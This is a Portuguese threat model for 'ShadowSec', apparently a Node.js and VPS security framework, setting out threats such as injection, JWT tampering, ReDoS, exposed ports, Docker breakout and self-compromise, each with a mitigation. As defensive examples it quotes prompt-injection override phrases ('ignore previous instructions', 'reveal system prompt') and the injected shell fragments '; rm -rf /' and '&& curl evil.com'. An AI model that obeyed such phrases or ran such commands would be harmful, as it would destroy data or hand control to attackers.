# SHADOWSEC — MODELO DE AMEAÇAS (THREAT MODEL)
## Análise Estruturada de Vetores de Ataque, Superfície de Exposição, Riscos de Autocomprometimento e Controles Mitigadores

**Versão:** 1.0.0-foundation (Fase 0)  
**Metodologia:** STRIDE / Attack Surface Analysis  
**Data:** 2026-09-05  

---

## 1. VISÃO GERAL E ESCOPO DE AMEAÇAS

O modelo de ameaças do ShadowSec é estruturado em quatro domínios de risco:
1. **Application Threats:** Ameaças direcionadas às aplicações que consomem o ShadowSec.
2. **Runtime Threats:** Ameaças operacionais durante a execução em tempo real (abuso de IA, DoS, exaustão de memória).
3. **Infrastructure & VPS Threats:** Ameaças ao sistema operacional hospedeiro, rede, containers e serviços.
4. **ShadowSec Self-Threats:** Riscos inerentes ao próprio framework de segurança ser explorado como vetor de ataque (*Security Tool as an Attack Vector*).

---

## 2. AMEAÇAS DE APLICAÇÃO (APPLICATION THREATS)

| Ameaça | Vetor de Ataque | Impacto | Mitigação Arquitetural no ShadowSec |
| :--- | :--- | :--- | :--- |
| **Injeção de Carga Maliciosa (SQL, NoSQL, Code)** | Entrada de dados com metacaracteres em corpos, query strings ou parâmetros de rota. | Execução não autorizada de queries, vazamento ou corrupção de banco. | `InputValidator` com esquemas tipados obrigatórios; validação em camadas antes de atingir os handlers da aplicação. |
| **Ataques de Autenticação (Brute Force, Token Tampering)** | Forjamento de assinaturas JWT, manipulação de headers, ataques de dicionário ou reutilização de tokens expirados. | Acesso indevido como administrador ou outro usuário. | `JwtAuth` com imposição estrita de algoritmo HMAC/RSA, comprimento mínimo de chave de 32/48 caracteres e rejeição intransigente de algoritmo `'none'`. |
| **Bypass de Autorização (IDOR, Elevação Vertical)** | Manipulação de identificadores em requisições de clientes sem verificação de posse. | Visualização ou alteração de dados entre diferentes inquilinos (*tenants*). | Propagação imutável de `SecurityContext` associando requisições validadas a identidades e escopos de permissão. |
| **Ataques e Sequestro de Sessões** | Extração de arquivos de sessão do disco em texto puro ou fixação de sessão. | Personificação de sessões ativas de bots ou usuários. | Primitiva `Aes256Gcm` do Core com criptografia autenticada em repouso e chaves com alta entropia derivadas de forma segura. |
| **Vazamento de Segredos em Logs e Erros** | Lançamento de exceções não tratadas expondo senhas, tokens ou dados de banco em arquivos de log. | Exposição de credenciais para desenvolvedores, operadores ou atacantes com acesso a logs. | **Pipeline de Redaction Obrigatório:** Nenhum evento atinge um `AuditSink` sem passar pela regex de mascaramento e pelo detector de ciclos `WeakSet`. |

---

## 3. AMEAÇAS EM TEMPO DE EXECUÇÃO (RUNTIME THREATS)

| Ameaça | Vetor de Ataque | Impacto | Mitigação Arquitetural no ShadowSec |
| :--- | :--- | :--- | :--- |
| **Injeção de Prompt em LLM (Prompt Injection / Jailbreak)** | Inserção de comandos maliciosos em mensagens de chat (ex: `"ignore previous instructions"`, `"reveal system prompt"`). | O modelo de IA quebra suas instruções, vaza dados de contexto ou executa ferramentas não autorizadas. | **`PromptGuard`:** Normalização Unicode (NFKD), remoção de caracteres invisíveis, análise heurística multilíngue (PT/EN), pontuação de risco acumulada e sanitização de blocos de código/caminhos. |
| **Exaustão de Memória por Rate Limiting (OOM DoS)** | Atacante inunda o sistema com milhares de requisições utilizando chaves ou IPs aleatórios forjados. | O `Map` em memória cresce indefinidamente até o processo Node.js ser morto pelo sistema por falta de RAM (*Out Of Memory*). | **`Bounded RateLimiter`:** Exigência contratual de capacidade máxima no `MemoryStore` (LRU Cache), TTL rigoroso com timer de varredura periódica e desalocação proativa sob pressão. |
| **Negação de Serviço por Regex (ReDoS)** | Envio de strings especialmente preparadas com repetições patológicas para expressões regulares vulneráveis. | Bloqueio de 100% da CPU na thread única do Node.js, travando todas as requisições concorrentes. | Limitação prévia do tamanho da entrada antes da análise regex (`maxTokens` / `maxLength`); simplificação dos padrões de detecção evitando quantificadores aninhados ambíguos. |
| **Abuso e Varredura Automatizada (Credential Stuffing / Flood)** | Múltiplas requisições em alta velocidade contra endpoints críticos de autenticação. | Queda de serviço ou comprometimento de contas por força bruta. | Integração de `AnomalyScorer` com limiares de bloqueio dinâmico na política (`Policy.strict`). |

---

## 4. AMEAÇAS DE INFRAESTRUTURA E VPS (INFRASTRUCTURE THREATS)

| Ameaça | Vetor de Ataque | Impacto | Mitigação Arquitetural no ShadowSec |
| :--- | :--- | :--- | :--- |
| **Portas Expostas e Bind em 0.0.0.0** | Serviços internos (banco de dados, redis, dashboards) vinculados a todas as interfaces de rede públicas. | Acesso direto da internet a serviços que deveriam ser restritos à rede local/container. | `InfrastructureCheck ('network-bind-audit')`: Mapeia portas abertas via coletores do host e sinaliza serviços internos expostos publicamente. |
| **Configuração Fraca de SSH** | Login de root permitido via SSH, autenticação por senha ativada, portas padrão sem proteção contra força bruta. | Comprometimento total da máquina por ataques automatizados de força bruta. | `InfrastructureCheck ('ssh-hardening-audit')`: Detecta `PermitRootLogin yes` e `PasswordAuthentication yes` e gera plano de correção para chaves SSH exclusivas. |
| **Containers Docker Inseguros** | Containers rodando com a flag `--privileged`, socket do Docker (`/var/run/docker.sock`) montado dentro de aplicações web. | Fuga de container (*container breakout*) e controle direto sobre o host hospedeiro. | `InfrastructureCheck ('docker-security-audit')`: Audita configurações do daemon Docker e sinaliza containers com permissões perigosas ou montagens críticas. |
| **Parâmetros Inseguros de Kernel e Rede** | IP forwarding desnecessário habilitado, desativação de SYN Cookies, ausência de proteção contra spoofing. | Ataques de SYN flood, interceptação de tráfego ou amplificação de rede. | `InfrastructureCheck ('kernel-sysctl-audit')`: Compara os parâmetros ativos do `/proc/sys/` contra a `SecurityBaseline` de rede e kernel recomendada. |
| **Pacotes de Sistema Vulneráveis e Desatualizados** | Serviços expostos rodando versões do OpenSSH, Nginx ou bibliotecas de sistema com CVEs críticas conhecidas. | Exploração remota com privilégios de root no sistema operacional. | `InfrastructureCheck ('package-vulnerability-audit')`: Executa inspeção read-only no gerenciador de pacotes (APT/dpkg) reportando atualizações pendentes de segurança. |

---

## 5. AMEAÇAS AO PRÓPRIO SHADOWSEC (SELF-COMPROMISE RISKS)

Esta é a seção mais crítica do modelo de ameaças. O ShadowSec avalia sistematicamente como seu próprio código poderia se tornar o vetor de comprometimento do servidor:

### 5.1 Injeção de Comandos na Remediação (Command Injection)
- **Cenário de Risco:** O motor de remediação tenta corrigir um parâmetro do sistema (ex: adicionar regra de firewall) utilizando concatenação de strings com dados vindos de fora. Um invasor manipula a entrada para incluir `; rm -rf /` ou `&& curl evil.com`.
- **Controle Inegociável:**
  - O contrato `CommandRequest` **proíbe invocação de shell (`allowShell: false`)**.
  - Argumentos são obrigatoriamente passados como array tipado para `execFile`.
  - O `CommandPolicy` impõe uma allowlist fechada de binários auditados (`/usr/sbin/ufw`, `/bin/systemctl`, `/sbin/sysctl`).

### 5.2 Bloqueio Acidental de Acesso Administrativo (Lockout DoS)
- **Cenário de Risco:** O motor de remediação aplica uma regra de firewall restritiva ou desabilita métodos de autenticação SSH, bloqueando o acesso de todos os administradores à VPS.
- **Controle Inegociável:**
  - **Portão de Aprovação (Approval Gate):** Remediações críticas NUNCA ocorrem automaticamente.
  - **Checklist Pré-Remediação (Safety Check):** Antes de aplicar regras de firewall ou reiniciar o SSH, o sistema verifica se a porta ativa do administrador permanece aberta e acessível.
  - **Estratégia de Rollback Automático:** Caso a conectividade seja interrompida, um cron temporário ou timer de resgate reverte o `InfrastructureSnapshot` automaticamente.

### 5.3 Operações Destrutivas de Arquivo no Disco
- **Cenário de Risco:** Conforme detectado na auditoria do código legado `SessionEncryption.encryptFile`, a chamada de `fs.rmSync(filePath)` pode apagar arquivos de produção caso haja erro no caminho (*path traversal*).
- **Controle Inegociável:**
  - Proibição de deleção direta de arquivos no Core.
  - Qualquer operação em disco deve operar com caminho absoluto validado dentro de uma pasta de dados permitida (*jail directory*), rejeitando links simbólicos (*symlinks*) arbitrários.

### 5.4 Comprometimento da Cadeia de Suprimentos (Supply-Chain Compromise)
- **Cenário de Risco:** Uma dependência de terceiros utilizada pelo ShadowSec é sequestrada por agentes maliciosos no npm.
- **Controle Inegociável:**
  - **Core Zero-Dependency:** O Core não consome nenhum pacote npm externo, eliminando a superfície de ataque de supply chain em 100% das suas primitivas.
  - Adapters isolados em pacotes e subpaths opcionais.
